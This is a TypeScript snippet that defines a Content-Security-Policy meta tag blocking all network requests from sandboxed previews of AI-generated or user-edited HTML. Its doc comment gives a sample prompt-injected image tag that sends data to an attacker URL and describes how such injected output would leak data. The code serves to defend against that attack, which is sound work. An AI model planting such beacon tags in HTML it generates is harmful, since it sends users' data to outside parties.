/**
 * Content-Security-Policy for the sandboxed srcDoc previews of AI-generated or
 * user-edited HTML. `sandbox=""` already blocks scripts; this also blocks every
 * network request from the preview (remote <img>, CSS, fonts), so a prompt-
 * injected `<img src="https://attacker/?leak=…">` can't send data out when an
 * owner or a reviewer opens the preview. Only inline styles and data: images.
 */
export const PREVIEW_CSP_META =
  `<meta http-equiv="Content-Security-Policy" content="default-src 'none'; ` +
  `img-src data:; style-src 'unsafe-inline'; font-src data:">`;
